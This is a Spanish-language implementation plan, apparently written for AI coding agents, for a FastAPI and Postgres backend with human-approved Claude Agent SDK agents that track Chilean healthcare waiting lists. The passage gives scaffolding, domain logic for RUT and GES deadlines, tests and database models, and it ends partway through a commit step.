# Backend de agentes (Recolector y Contralor) — plan de implementación

> **Estado: ejecutado. El código que produjo está en cuenta regresiva.**
> `web/docs/superpowers/specs/2026-08-05-migrar-api-a-nextjs-design.md` porta este
> backend a TypeScript dentro de `web` y elimina `api/` en su fase 6.
>
> **Lo que muere es la implementación, no el diseño.** Las decisiones que este
> plan fijó siguen siendo normativas y se portan tal cual:
>
> - Ningún agente actúa sin aprobación humana. El Contralor no expone ninguna
>   herramienta que mute el estado clínico; su única salida es una `Propuesta`
>   en estado `pendiente`.
> - El dominio son funciones puras sin I/O, con la fecha siempre inyectada.
> - Los agentes solo tocan el estado por herramientas in-process validadas.
> - Los valores de riesgo, los estados de propuesta, incidencia y corrida, y los
>   cinco hitos de la ruta, con sus nombres exactos.
>
> Correspondencias pieza por pieza de Python a TypeScript —`contextvars` a
> `AsyncLocalStorage`, `BackgroundTasks` a `after()`, `sse-starlette` a
> `ReadableStream`, `@tool` a `tool()` del SDK de TypeScript— en la tabla
> «Correspondencias Python → TypeScript» de ese diseño.
>
> Dos piezas cambian de forma al portarse, con razón anotada allí: `BusEventos`
> **se elimina** y el seguimiento en vivo pasa a ser polling de la tabla
> `evento_corrida`; y `FuenteArchivos` (el adaptador openpyxl/pypdf) **no se
> porta**, porque el Recolector lee los PDF con la herramienta `Read` del SDK. Su
> `Protocol` sí, porque es el contrato de los conectores que vienen después.

> **For agentic workers:** REQUIRED SUB-SKILL: Use superpowers:subagent-driven-development (recommended) or superpowers:executing-plans to implement this plan task-by-task. Steps use checkbox (`- [ ]`) syntax for tracking.

**Goal:** Construir un backend FastAPI que implemente con el Claude Agent SDK los agentes Recolector y Contralor, persista en Postgres y exponga por HTTP el contrato de lectura del prototipo de `web/`.

**Architecture:** Tres capas con una regla que las ordena: el agente decide, el código determinista ejecuta y persiste. El dominio son funciones puras sin I/O con la fecha inyectada; los agentes solo tocan el estado a través de herramientas MCP in-process que validan con Pydantic; los routers de FastAPI son finos y delegan al servicio de corridas.

**Tech Stack:** Python 3.12, uv, FastAPI, SQLAlchemy 2.0 async + asyncpg, Alembic, Pydantic v2, `claude-agent-sdk`, `sse-starlette`, pytest + pytest-asyncio + httpx, Postgres 16 en Docker.

## Global Constraints

- Spec de referencia: `docs/superpowers/specs/2026-08-05-agentes-backend-design.md`. Toda duda se resuelve contra ese documento.
- **Ningún agente actúa sin aprobación humana.** El Contralor no expone ninguna herramienta que mute el estado clínico; su única salida es crear una `Propuesta` en estado `pendiente`.
- Las funciones de `app/dominio/` son puras: sin I/O, sin acceso a base de datos y **sin llamar a `date.today()`**. La fecha actual siempre entra como parámetro `hoy`.
- Un solo worker de Uvicorn. El `cwd` que se pasa a `ClaudeAgentOptions` es fijo y explícito.
- Python `>=3.11,<3.14`. El entorno se crea con `uv venv --python 3.12` (asyncpg no tiene wheels estables para 3.14).
- Todo el texto visible —mensajes de commit, docstrings, comentarios, descripciones de herramientas, campos de la API— en español neutro. Los identificadores de código también en español, salvo términos técnicos establecidos.
- Los valores de riesgo son exactamente `"rojo"`, `"ambar"`, `"verde"` (sin tilde en `ambar`, para que sirvan como identificadores y valores de query string).
- Los estados de propuesta son `"pendiente"`, `"aprobada"`, `"rechazada"`. Los de incidencia, `"abierta"` y `"resuelta"`. Los de corrida, `"en_curso"`, `"terminada"`, `"fallida"`.
- `pytest.ini_options` usa `asyncio_mode = "auto"`: no hace falta decorar los tests async.
- Commits frecuentes: uno por tarea como mínimo, con el prefijo convencional (`feat:`, `test:`, `chore:`, `docs:`).

## Estructura de archivos

| Archivo | Responsabilidad |
|---|---|
| `pyproject.toml` | Dependencias y configuración de pytest y ruff |
| `docker-compose.yml` | Postgres 16 para desarrollo y pruebas |
| `app/config.py` | Ajustes desde entorno (`pydantic-settings`) |
| `app/main.py` | Creación de la app y montaje de routers |
| `app/dominio/rut.py` | Validación de RUT chileno |
| `app/dominio/riesgo.py` | `dias_espera`, `estado_ges`, `clasificar_riesgo` |
| `app/dominio/trazabilidad.py` | `cobertura_fuentes` |
| `app/db/base.py` | `Base` declarativa |
| `app/db/modelos.py` | Tablas SQLAlchemy |
| `app/db/sesion.py` | Engine, `session_factory`, dependencia `obtener_sesion` |
| `app/db/repos.py` | Consultas reutilizadas por routers y herramientas |
| `app/api/esquemas.py` | Modelos Pydantic de entrada y salida |
| `app/api/lectura.py` | Endpoints GET del contrato de `web/` |
| `app/api/decisiones.py` | `PATCH` de propuestas e incidencias |
| `app/api/corridas.py` | Lanzar corridas, SSE de eventos, continuar |
| `app/fuentes/base.py` | Protocolo `Fuente` y `RegistroCrudo` |
| `app/fuentes/archivos.py` | Adaptador de carpeta de archivos |
| `app/agentes/contexto.py` | `ContextVar` con el contexto de la corrida en curso |
| `app/agentes/permisos.py` | `can_use_tool`: confina rutas y restringe Bash |
| `app/agentes/recolector.py` | Herramientas y opciones del Recolector |
| `app/agentes/contralor.py` | Herramientas y opciones del Contralor |
| `app/corridas/bus.py` | Publicación y suscripción de eventos en memoria |
| `app/corridas/traduccion.py` | Mensajes del SDK → eventos estables de la API |
| `app/corridas/servicio.py` | Ejecución de una corrida de principio a fin |
| `scripts/exportar_openapi.py` | Genera `docs/openapi.json` |

**Decisión de implementación que el spec no fija:** los eventos de una corrida se persisten en una tabla `evento_corrida` además de publicarse en memoria. SSE no tiene replay, así que un cliente que se conecta tarde o se reconecta necesita leer el histórico antes de seguir en vivo. Sin esa tabla, el endpoint de eventos solo sirve si el cliente se conecta antes de que empiece la corrida.

---

### Task 1: Andamiaje del proyecto

**Files:**
- Create: `pyproject.toml`, `.env.example`, `docker-compose.yml`, `app/__init__.py`, `app/config.py`, `app/main.py`, `tests/__init__.py`, `tests/test_salud.py`

**Interfaces:**
- Consumes: nada.
- Produces: `app.config.Ajustes` con los campos `database_url: str`, `test_database_url: str`, `carpeta_fuentes: Path`, `cwd_agentes: Path`; la función `obtener_ajustes() -> Ajustes`; y `app.main.crear_app() -> FastAPI`.

- [ ] **Step 1: Crear el entorno y el `pyproject.toml`**

```bash
cd /Users/muruna/Documents/talacea/api
uv venv --python 3.12
```

Crear `pyproject.toml`:

```toml
[project]
name = "talacea-api"
version = "0.1.0"
description = "Backend de agentes para la gestion de listas de espera"
requires-python = ">=3.11,<3.14"
dependencies = [
    "fastapi>=0.115",
    "uvicorn[standard]>=0.32",
    "sqlalchemy[asyncio]>=2.0.36",
    "asyncpg>=0.30",
    "alembic>=1.14",
    "pydantic>=2.9",
    "pydantic-settings>=2.6",
    "claude-agent-sdk>=0.1.0",
    "sse-starlette>=2.1",
    "openpyxl>=3.1",
    "pypdf>=5.1",
]

[dependency-groups]
dev = [
    "pytest>=8.3",
    "pytest-asyncio>=0.24",
    "httpx>=0.28",
    "ruff>=0.8",
]

[tool.pytest.ini_options]
asyncio_mode = "auto"
testpaths = ["tests"]
markers = [
    "llm: pruebas que llaman al modelo real; excluidas por defecto",
]
addopts = "-m 'not llm'"

[tool.ruff]
line-length = 100
```

- [ ] **Step 2: Instalar las dependencias**

Run: `uv sync`
Expected: crea `.venv` y `uv.lock` sin errores.

- [ ] **Step 3: Escribir el test que falla**

Crear `tests/__init__.py` vacío y `tests/test_salud.py`:

```python
import httpx

from app.main import crear_app


async def test_salud_responde_ok():
    app = crear_app()
    transporte = httpx.ASGITransport(app=app)
    async with httpx.AsyncClient(transport=transporte, base_url="http://test") as cliente:
        respuesta = await cliente.get("/salud")

    assert respuesta.status_code == 200
    assert respuesta.json() == {"estado": "ok"}
```

- [ ] **Step 4: Ejecutar el test para verificar que falla**

Run: `uv run pytest tests/test_salud.py -v`
Expected: FAIL con `ModuleNotFoundError: No module named 'app'`.

- [ ] **Step 5: Escribir la implementación mínima**

Crear `app/__init__.py` vacío. Crear `app/config.py`:

```python
"""Ajustes del backend, leidos desde variables de entorno."""

from functools import lru_cache
from pathlib import Path

from pydantic_settings import BaseSettings, SettingsConfigDict


class Ajustes(BaseSettings):
    """Configuracion del proceso. Se lee una sola vez y se cachea."""

    model_config = SettingsConfigDict(env_file=".env", extra="ignore")

    database_url: str = "postgresql+asyncpg://talacea:talacea@localhost:5432/talacea"
    test_database_url: str = (
        "postgresql+asyncpg://talacea:talacea@localhost:5432/talacea_test"
    )
    carpeta_fuentes: Path = Path("datos_muestra")
    # Directorio de trabajo fijo para el SDK. Determina donde quedan los
    # transcripts de sesion, por eso no puede variar entre corridas.
    cwd_agentes: Path = Path("datos_muestra")


@lru_cache
def obtener_ajustes() -> Ajustes:
    return Ajustes()
```

Crear `app/main.py`:

```python
"""Punto de entrada de la aplicacion."""

from fastapi import FastAPI


def crear_app() -> FastAPI:
    app = FastAPI(
        title="Talacea — backend de agentes",
        description="Recolector y Contralor sobre listas de espera de la red asistencial.",
        version="0.1.0",
    )

    @app.get("/salud", tags=["operacion"])
    async def salud() -> dict[str, str]:
        """Verificacion de vida del proceso."""
        return {"estado": "ok"}

    return app


app = crear_app()
```

- [ ] **Step 6: Ejecutar el test para verificar que pasa**

Run: `uv run pytest tests/test_salud.py -v`
Expected: PASS.

- [ ] **Step 7: Crear `docker-compose.yml` y `.env.example`**

`docker-compose.yml`:

```yaml
services:
  db:
    image: postgres:16
    environment:
      POSTGRES_USER: talacea
      POSTGRES_PASSWORD: talacea
      POSTGRES_DB: talacea
    ports:
      - "5432:5432"
    volumes:
      - datos_pg:/var/lib/postgresql/data

volumes:
  datos_pg:
```

`.env.example`:

```
DATABASE_URL=postgresql+asyncpg://talacea:talacea@localhost:5432/talacea
TEST_DATABASE_URL=postgresql+asyncpg://talacea:talacea@localhost:5432/talacea_test
CARPETA_FUENTES=datos_muestra
CWD_AGENTES=datos_muestra
ANTHROPIC_API_KEY=
```

- [ ] **Step 8: Levantar Postgres y crear la base de pruebas**

```bash
docker compose up -d
docker compose exec db psql -U talacea -c "CREATE DATABASE talacea_test;"
```

Expected: `CREATE DATABASE`. Si responde que ya existe, continuar.

- [ ] **Step 9: Commit**

```bash
git add pyproject.toml uv.lock docker-compose.yml .env.example app tests
git commit -m "chore: andamiaje de FastAPI con verificacion de salud"
```

---

### Task 2: Dominio puro

**Files:**
- Create: `app/dominio/__init__.py`, `app/dominio/rut.py`, `app/dominio/riesgo.py`, `app/dominio/trazabilidad.py`, `tests/test_dominio.py`

**Interfaces:**
- Consumes: nada.
- Produces:
  - `validar_rut(rut: str) -> bool`
  - `EpisodioLike` (Protocol con `fecha_ingreso: date`, `es_ges: bool`, `plazo_ges_dias: int | None`, `fecha_ultimo_movimiento: date`)
  - `dias_espera(episodio: EpisodioLike, hoy: date) -> int`
  - `EstadoGes` (dataclass: `aplica: bool`, `dia_actual: int | None`, `plazo: int | None`, `vencido: bool`)
  - `estado_ges(episodio: EpisodioLike, hoy: date) -> EstadoGes`
  - `Riesgo = Literal["rojo", "ambar", "verde"]`
  - `clasificar_riesgo(episodio: EpisodioLike, hoy: date) -> Riesgo`
  - `HitoLike` (Protocol con `tipo: str`, `fecha: date`, `fuente: str`)
  - `CoberturaHito` (dataclass: `tipo: str`, `fuentes: frozenset[str]`, `inconsistente: bool`)
  - `cobertura_fuentes(hitos: Sequence[HitoLike]) -> list[CoberturaHito]`

- [ ] **Step 1: Escribir los tests que fallan**

Crear `tests/test_dominio.py`:

```python
from dataclasses import dataclass
from datetime import date

from app.dominio.riesgo import clasificar_riesgo, dias_espera, estado_ges
from app.dominio.rut import validar_rut
from app.dominio.trazabilidad import cobertura_fuentes

HOY = date(2026, 8, 5)


@dataclass
class EpisodioFalso:
    fecha_ingreso: date
    es_ges: bool
    plazo_ges_dias: int | None
    fecha_ultimo_movimiento: date


@dataclass
class HitoFalso:
    tipo: str
    fecha: date
    fuente: str


def episodio(*, dias_en_lista: int, ges: bool = False, plazo: int | None = None,
             dias_sin_movimiento: int = 0) -> EpisodioFalso:
    return EpisodioFalso(
        fecha_ingreso=date.fromordinal(HOY.toordinal() - dias_en_lista),
        es_ges=ges,
        plazo_ges_dias=plazo,
        fecha_ultimo_movimiento=date.fromordinal(HOY.toordinal() - dias_sin_movimiento),
    )


def test_rut_valido():
    assert validar_rut("12.345.678-5") is True


def test_rut_con_digito_verificador_incorrecto():
    assert validar_rut("12.345.678-9") is False


def test_rut_con_k_como_digito_verificador():
    assert validar_rut("20.347.878-K") is True


def test_rut_sin_formato_reconocible():
    assert validar_rut("no-es-un-rut") is False


def test_dias_espera_cuenta_desde_el_ingreso():
    assert dias_espera(episodio(dias_en_lista=324), HOY) == 324


def test_estado_ges_no_aplica_cuando_el_episodio_no_es_ges():
    resultado = estado_ges(episodio(dias_en_lista=100), HOY)
    assert resultado.aplica is False
    assert resultado.vencido is False


def test_estado_ges_vencido_en_el_borde():
    # Plazo de 60 dias, lleva 61 en lista: vencido.
    resultado = estado_ges(episodio(dias_en_lista=61, ges=True, plazo=60), HOY)
    assert resultado.aplica is True
    assert resultado.dia_actual == 61
    assert resultado.plazo == 60
    assert resultado.vencido is True


def test_estado_ges_en_plazo_el_ultimo_dia():
    resultado = estado_ges(episodio(dias_en_lista=60, ges=True, plazo=60), HOY)
    assert resultado.vencido is False


def test_riesgo_rojo_por_ges_vencido():
    assert clasificar_riesgo(episodio(dias_en_lista=61, ges=True, plazo=60), HOY) == "rojo"


def test_riesgo_rojo_por_ges_a_cinco_dias_de_vencer():
    assert clasificar_riesgo(episodio(dias_en_lista=55, ges=True, plazo=60), HOY) == "rojo"


def test_riesgo_no_es_rojo_a_seis_dias_de_vencer():
    assert clasificar_riesgo(episodio(dias_en_lista=54, ges=True, plazo=60), HOY) != "rojo"


def test_riesgo_ambar_por_treinta_y_un_dias_sin_movimiento():
    assert clasificar_riesgo(
        episodio(dias_en_lista=100, dias_sin_movimiento=31), HOY
    ) == "ambar"


def test_riesgo_verde_con_treinta_dias_exactos_sin_movimiento():
    assert clasificar_riesgo(
        episodio(dias_en_lista=100, dias_sin_movimiento=30), HOY
    ) == "verde"


def test_riesgo_rojo_gana_sobre_ambar():
    caso = episodio(dias_en_lista=61, ges=True, plazo=60, dias_sin_movimiento=90)
    assert clasificar_riesgo(caso, HOY) == "rojo"


def test_cobertura_agrupa_fuentes_por_tipo_de_hito():
    hitos = [
        HitoFalso("derivacion", date(2025, 9, 1), "HIS"),
        HitoFalso("derivacion", date(2025, 9, 1), "SIGTE"),
    ]
    resultado = cobertura_fuentes(hitos)
    assert len(resultado) == 1
    assert resultado[0].fuentes == frozenset({"HIS", "SIGTE"})
    assert resultado[0].inconsistente is False


def test_cobertura_marca_inconsistencia_cuando_las_fechas_difieren():
    hitos = [
        HitoFalso("agendamiento", date(2025, 9, 1), "HIS"),
        HitoFalso("agendamiento", date(2025, 9, 8), "Excel SOME"),
    ]
    resultado = cobertura_fuentes(hitos)
    assert resultado[0].inconsistente is True


def test_cobertura_sin_hitos_devuelve_lista_vacia():
    assert cobertura_fuentes([]) == []
```

- [ ] **Step 2: Ejecutar los tests para verificar que fallan**

Run: `uv run pytest tests/test_dominio.py -v`
Expected: FAIL con `ModuleNotFoundError: No module named 'app.dominio'`.

- [ ] **Step 3: Implementar `app/dominio/rut.py`**

Crear `app/dominio/__init__.py` vacío y `app/dominio/rut.py`:

```python
"""Validacion del RUT chileno."""

import re

_LIMPIEZA = re.compile(r"[.\-\s]")


def validar_rut(rut: str) -> bool:
    """Indica si el RUT tiene un digito verificador correcto (modulo 11)."""
    limpio = _LIMPIEZA.sub("", rut).upper()
    if len(limpio) < 2:
        return False

    cuerpo, verificador = limpio[:-1], limpio[-1]
    if not cuerpo.isdigit():
        return False

    suma = 0
    multiplicador = 2
    for digito in reversed(cuerpo):
        suma += int(digito) * multiplicador
        multiplicador = 2 if multiplicador == 7 else multiplicador + 1

    resto = 11 - (suma % 11)
    esperado = {11: "0", 10: "K"}.get(resto, str(resto))
    return verificador == esperado
```

- [ ] **Step 4: Implementar `app/dominio/riesgo.py`**

```python
"""Calculo de espera, plazo GES y semaforo de riesgo.

Todas las funciones reciben `hoy` como parametro: ninguna consulta el reloj,
para que las pruebas sean deterministas.
"""

from dataclasses import dataclass
from datetime import date
from typing import Literal, Protocol

Riesgo = Literal["rojo", "ambar", "verde"]

#: Dias de holgura antes del vencimiento GES que ya se consideran criticos.
DIAS_ALERTA_GES = 5
#: Dias sin movimiento a partir de los cuales el caso se marca en ambar.
DIAS_SIN_MOVIMIENTO_ALERTA = 30


class EpisodioLike(Protocol):
    """Campos que el dominio necesita de un episodio.

    Es un protocolo estructural: lo satisfacen tanto el modelo ORM como las
    dataclasses de las pruebas, sin que el dominio dependa de la base de datos.
    """

    fecha_ingreso: date
    es_ges: bool
    plazo_ges_dias: int | None
    fecha_ultimo_movimiento: date


@dataclass(frozen=True)
class EstadoGes:
    aplica: bool
    dia_actual: int | None
    plazo: int | None
    vencido: bool


def dias_espera(episodio: EpisodioLike, hoy: date) -> int:
    """Dias transcurridos desde el ingreso a la lista de espera."""
    return (hoy - episodio.fecha_ingreso).days


def estado_ges(episodio: EpisodioLike, hoy: date) -> EstadoGes:
    """Situacion del episodio respecto de su plazo GES."""
    if not episodio.es_ges or episodio.plazo_ges_dias is None:
        return EstadoGes(aplica=False, dia_actual=None, plazo=None, vencido=False)

    dia_actual = dias_espera(episodio, hoy)
    return EstadoGes(
        aplica=True,
        dia_actual=dia_actual,
        plazo=episodio.plazo_ges_dias,
        vencido=dia_actual > episodio.plazo_ges_dias,
    )


def clasificar_riesgo(episodio: EpisodioLike, hoy: date) -> Riesgo:
    """Semaforo del episodio.

    Rojo si es GES y esta vencido o a menos de cinco dias de vencer; ambar si
    lleva mas de treinta dias sin movimiento; verde en el resto de los casos.
    El rojo tiene prioridad sobre el ambar.
    """
    ges = estado_ges(episodio, hoy)
    if ges.aplica:
        assert ges.dia_actual is not None and ges.plazo is not None
        if ges.vencido or (ges.plazo - ges.dia_actual) <= DIAS_ALERTA_GES:
            return "rojo"

    sin_movimiento = (hoy - episodio.fecha_ultimo_movimiento).days
    if sin_movimiento > DIAS_SIN_MOVIMIENTO_ALERTA:
        return "ambar"

    return "verde"
```

- [ ] **Step 5: Implementar `app/dominio/trazabilidad.py`**

```python
"""Cobertura de hitos por fuente y deteccion de inconsistencias."""

from collections import defaultdict
from dataclasses import dataclass
from datetime import date
from typing import Protocol, Sequence


class HitoLike(Protocol):
    tipo: str
    fecha: date
    fuente: str


@dataclass(frozen=True)
class CoberturaHito:
    tipo: str
    fuentes: frozenset[str]
    inconsistente: bool


def cobertura_fuentes(hitos: Sequence[HitoLike]) -> list[CoberturaHito]:
    """Matriz hito x fuente.

    Un hito queda marcado como inconsistente cuando dos fuentes distintas lo
    fechan en dias distintos: ese es el caso que un gestor debe revisar.
    """
    por_tipo: dict[str, tuple[set[str], set[date]]] = defaultdict(lambda: (set(), set()))
    orden: list[str] = []

    for hito in hitos:
        if hito.tipo not in por_tipo:
            orden.append(hito.tipo)
        fuentes, fechas = por_tipo[hito.tipo]
        fuentes.add(hito.fuente)
        fechas.add(hito.fecha)

    return [
        CoberturaHito(
            tipo=tipo,
            fuentes=frozenset(por_tipo[tipo][0]),
            inconsistente=len(por_tipo[tipo][1]) > 1,
        )
        for tipo in orden
    ]
```

- [ ] **Step 6: Ejecutar los tests para verificar que pasan**

Run: `uv run pytest tests/test_dominio.py -v`
Expected: PASS, 17 tests.

- [ ] **Step 7: Commit**

```bash
git add app/dominio tests/test_dominio.py
git commit -m "feat: dominio puro de espera, plazo GES, riesgo y trazabilidad"
```

---

### Task 3: Modelos, base de datos y fixtures de prueba

**Files:**
- Create: `app/db/__init__.py`, `app/db/base.py`, `app/db/modelos.py`, `app/db/sesion.py`, `tests/conftest.py`, `tests/test_modelos.py`
- Create: `alembic.ini`, `alembic/env.py`, `alembic/script.py.mako`, `alembic/versions/`

**Interfaces:**
- Consumes: `app.config.obtener_ajustes`.
- Produces:
  - `app.db.base.Base`
  - Modelos: `Paciente`, `Episodio`, `Hito`, `Propuesta`, `Fuente`, `Incidencia`, `Corrida`, `EventoCorrida` (todos con `id: uuid.UUID` como clave primaria)
  - `app.db.sesion.crear_engine(url: str)`, `crear_session_factory(url: str) -> async_sessionmaker[AsyncSession]`, `obtener_sesion() -> AsyncGenerator[AsyncSession, None]` (dependencia de FastAPI)
  - Fixtures de pytest: `sesion` (AsyncSession con rollback por test) y `cliente` (httpx.AsyncClient con la dependencia sobreescrita)

- [ ] **Step 1: Escribir el test que falla**

Crear `tests/test_modelos.py`:

```python
from datetime import date

import sqlalchemy as sa

from app.db.modelos import Episodio, Paciente


async def test_se_puede_persistir_y_leer_un_episodio(sesion):
    paciente = Paciente(
        nombre="Rosa Millaray Coñuepan",
        rut="12.345.678-5",
        edad=68,
        prevision="FONASA B",
    )
    sesion.add(paciente)
    await sesion.flush()

    episodio = Episodio(
        paciente_id=paciente.id,
        especialidad="Traumatologia",
        establecimiento="Hospital Regional",
        fecha_ingreso=date(2025, 9, 15),
        es_ges=True,
        plazo_ges_dias=60,
        fecha_ultimo_movimiento=date(2026, 1, 10),
        estado_ruta="en_espera",
    )
    sesion.add(episodio)
    await sesion.flush()

    resultado = await sesion.scalar(sa.select(Episodio).where(Episodio.id == episodio.id))
    assert resultado is not None
    assert resultado.especialidad == "Traumatologia"
    assert resultado.paciente_id == paciente.id
```

- [ ] **Step 2: Ejecutar el test para verificar que falla**

Run: `uv run pytest tests/test_modelos.py -v`
Expected: FAIL con `ModuleNotFoundError: No module named 'app.db'`.

- [ ] **Step 3: Implementar `app/db/base.py` y `app/db/modelos.py`**

Crear `app/db/__init__.py` vacío y `app/db/base.py`:

```python
"""Base declarativa de SQLAlchemy."""

from sqlalchemy.orm import DeclarativeBase


class Base(DeclarativeBase):
    pass
```

Crear `app/db/modelos.py`:

```python
"""Tablas del backend.

Los identificadores son UUID generados en Python para que las herramientas de
los agentes puedan devolver el id sin round-trip adicional.
"""

import uuid
from datetime import date, datetime, timezone

from sqlalchemy import Boolean, Date, DateTime, Float, ForeignKey, Integer, String, Text
from sqlalchemy.dialects.postgresql import UUID as PgUUID
from sqlalchemy.orm import Mapped, mapped_column, relationship

from app.db.base import Base


def _ahora() -> datetime:
    return datetime.now(timezone.utc)


def _pk() -> Mapped[uuid.UUID]:
    return mapped_column(PgUUID(as_uuid=True), primary_key=True, default=uuid.uuid4)


class Paciente(Base):
    __tablename__ = "paciente"

    id: Mapped[uuid.UUID] = _pk()
    nombre: Mapped[str] = mapped_column(String(200))
    rut: Mapped[str] = mapped_column(String(20), unique=True, index=True)
    edad: Mapped[int] = mapped_column(Integer)
    prevision: Mapped[str] = mapped_column(String(50))

    episodios: Mapped[list["Episodio"]] = relationship(back_populates="paciente")


class Episodio(Base):
    __tablename__ = "episodio"

    id: Mapped[uuid.UUID] = _pk()
    paciente_id: Mapped[uuid.UUID] = mapped_column(ForeignKey("paciente.id"), index=True)
    especialidad: Mapped[str] = mapped_column(String(100), index=True)
    establecimiento: Mapped[str] = mapped_column(String(150))
    fecha_ingreso: Mapped[date] = mapped_column(Date)
    es_ges: Mapped[bool] = mapped_column(Boolean, default=False)
    plazo_ges_dias: Mapped[int | None] = mapped_column(Integer, nullable=True)
    fecha_ultimo_movimiento: Mapped[date] = mapped_column(Date)
    estado_ruta: Mapped[str] = mapped_column(String(50))

    paciente: Mapped[Paciente] = relationship(back_populates="episodios")
    hitos: Mapped[list["Hito"]] = relationship(back_populates="episodio")


class Hito(Base):
    __tablename__ = "hito"

    id: Mapped[uuid.UUID] = _pk()
    episodio_id: Mapped[uuid.UUID] = mapped_column(ForeignKey("episodio.id"), index=True)
    tipo: Mapped[str] = mapped_column(String(50))
    fecha: Mapped[date] = mapped_column(Date)
    fuente: Mapped[str] = mapped_column(String(100))

    episodio: Mapped[Episodio] = relationship(back_populates="hitos")


class Fuente(Base):
    __tablename__ = "fuente"

    id: Mapped[uuid.UUID] = _pk()
    nombre: Mapped[str] = mapped_column(String(100), unique=True)
    salud: Mapped[str] = mapped_column(String(20), default="verde")
    ultima_lectura: Mapped[datetime | None] = mapped_column(
        DateTime(timezone=True), nullable=True
    )
    registros_leidos: Mapped[int] = mapped_column(Integer, default=0)


class Corrida(Base):
    __tablename__ = "corrida"

    id: Mapped[uuid.UUID] = _pk()
    agente: Mapped[str] = mapped_column(String(30), index=True)
    estado: Mapped[str] = mapped_column(String(20), default="en_curso")
    session_id: Mapped[str | None] = mapped_column(String(100), nullable=True)
    iniciada_en: Mapped[datetime] = mapped_column(DateTime(timezone=True), default=_ahora)
    terminada_en: Mapped[datetime | None] = mapped_column(
        DateTime(timezone=True), nullable=True
    )
    costo_usd: Mapped[float | None] = mapped_column(Float, nullable=True)
    error: Mapped[str | None] = mapped_column(Text, nullable=True)


class EventoCorrida(Base):
    """Traza persistida de una corrida.

    SSE no tiene replay: un cliente que se conecta tarde o se reconecta lee
    primero esta tabla y luego sigue en vivo.
    """

    __tablename__ = "evento_corrida"

    id: Mapped[uuid.UUID] = _pk()
    corrida_id: Mapped[uuid.UUID] = mapped_column(ForeignKey("corrida.id"), index=True)
    orden: Mapped[int] = mapped_column(Integer)
    tipo: Mapped[str] = mapped_column(String(30))
    contenido: Mapped[str] = mapped_column(Text)
    creado_en: Mapped[datetime] = mapped_column(DateTime(timezone=True), default=_ahora)


class Propuesta(Base):
    """Accion que un agente sugiere y que una persona debe resolver.

    `accion_propuesta` guarda lo que dijo el agente; `accion_aprobada` guarda lo
    que finalmente autorizo la persona. Se guardan por separado para que la
    auditoria muestre que cambio un humano.
    """

    __tablename__ = "propuesta"

    id: Mapped[uuid.UUID] = _pk()
    episodio_id: Mapped[uuid.UUID] = mapped_column(ForeignKey("episodio.id"), index=True)
    corrida_id: Mapped[uuid.UUID | None] = mapped_column(
        ForeignKey("corrida.id"), nullable=True
    )
    agente: Mapped[str] = mapped_column(String(30))
    motivo: Mapped[str] = mapped_column(Text)
    accion_propuesta: Mapped[str] = mapped_column(Text)
    accion_aprobada: Mapped[str | None] = mapped_column(Text, nullable=True)
    nota: Mapped[str | None] = mapped_column(Text, nullable=True)
    estado: Mapped[str] = mapped_column(String(20), default="pendiente", index=True)
    resolutor: Mapped[str | None] = mapped_column(String(100), nullable=True)
    resuelta_en: Mapped[datetime | None] = mapped_column(
        DateTime(timezone=True), nullable=True
    )


class Incidencia(Base):
    __tablename__ = "incidencia"

    id: Mapped[uuid.UUID] = _pk()
    fuente: Mapped[str] = mapped_column(String(100))
    episodio_id: Mapped[uuid.UUID | None] = mapped_column(
        ForeignKey("episodio.id"), nullable=True
    )
    corrida_id: Mapped[uuid.UUID | None] = mapped_column(
        ForeignKey("corrida.id"), nullable=True
    )
    motivo: Mapped[str] = mapped_column(Text)
    estado: Mapped[str] = mapped_column(String(20), default="abierta", index=True)
```

- [ ] **Step 4: Implementar `app/db/sesion.py`**

```python
"""Engine, factoria de sesiones y dependencia de FastAPI."""

from collections.abc import AsyncGenerator
from functools import lru_cache

from sqlalchemy.ext.asyncio import (
    AsyncEngine,
    AsyncSession,
    async_sessionmaker,
    create_async_engine,
)

from app.config import obtener_ajustes


def crear_engine(url: str) -> AsyncEngine:
    return create_async_engine(url, pool_pre_ping=True)


def crear_session_factory(url: str) -> async_sessionmaker[AsyncSession]:
    return async_sessionmaker(crear_engine(url), expire_on_commit=False)


@lru_cache
def session_factory_de_la_app() -> async_sessionmaker[AsyncSession]:
    return crear_session_factory(obtener_ajustes().database_url)


async def obtener_sesion() -> AsyncGenerator[AsyncSession, None]:
    """Dependencia de FastAPI: una sesion por request."""
    async with session_factory_de_la_app()() as sesion:
        yield sesion
```

- [ ] **Step 5: Escribir `tests/conftest.py`**

```python
"""Fixtures compartidas.

Cada test corre dentro de una transaccion que se revierte al terminar, de modo
que las pruebas no se contaminan entre si y no hace falta limpiar tablas.
"""

import httpx
import pytest
from sqlalchemy.ext.asyncio import AsyncSession, async_sessionmaker

from app.config import obtener_ajustes
from app.db.base import Base
from app.db.sesion import crear_engine, obtener_sesion
from app.main import crear_app


@pytest.fixture(scope="session")
def engine_pruebas():
    return crear_engine(obtener_ajustes().test_database_url)


# `loop_scope="session"` es obligatorio: sin el, pytest-asyncio crea un event
# loop por test y el engine queda atado a un loop ya cerrado.
@pytest.fixture(scope="session", loop_scope="session", autouse=True)
async def esquema(engine_pruebas):
    async with engine_pruebas.begin() as conexion:
        await conexion.run_sync(Base.metadata.drop_all)
        await conexion.run_sync(Base.metadata.create_all)
    yield
    await engine_pruebas.dispose()


@pytest.fixture
async def sesion(engine_pruebas) -> AsyncSession:
    conexion = await engine_pruebas.connect()
    transaccion = await conexion.begin()
    factory = async_sessionmaker(bind=conexion, expire_on_commit=False)
    async with factory() as sesion:
        yield sesion
    await transaccion.rollback()
    await conexion.close()


@pytest.fixture
async def cliente(sesion) -> httpx.AsyncClient:
    app = crear_app()
    app.dependency_overrides[obtener_sesion] = lambda: sesion
    transporte = httpx.ASGITransport(app=app)
    async with httpx.AsyncClient(transport=transporte, base_url="http://test") as cliente:
        yield cliente
```

- [ ] **Step 6: Ejecutar los tests para verificar que pasan**

Run: `uv run pytest tests/test_modelos.py -v`
Expected: PASS. Postgres debe estar levantado (`docker compose up -d`).

- [ ] **Step 7: Inicializar Alembic y generar la primera migración**

```bash
uv run alembic init -t async alembic
```

En `alembic/env.py`, reemplazar el bloque de configuración por:

```python
from app.config import obtener_ajustes
from app.db.base import Base
from app.db import modelos  # noqa: F401 — importar para poblar los metadatos

config.set_main_option("sqlalchemy.url", obtener_ajustes().database_url)
target_metadata = Base.metadata
```

Luego:

```bash
uv run alembic revision --autogenerate -m "esquema inicial"
uv run alembic upgrade head
```

Expected: se crea un archivo en `alembic/versions/` con las ocho tablas y se aplica sin error.

- [ ] **Step 8: Commit**

```bash
git add app/db tests/conftest.py tests/test_modelos.py alembic alembic.ini
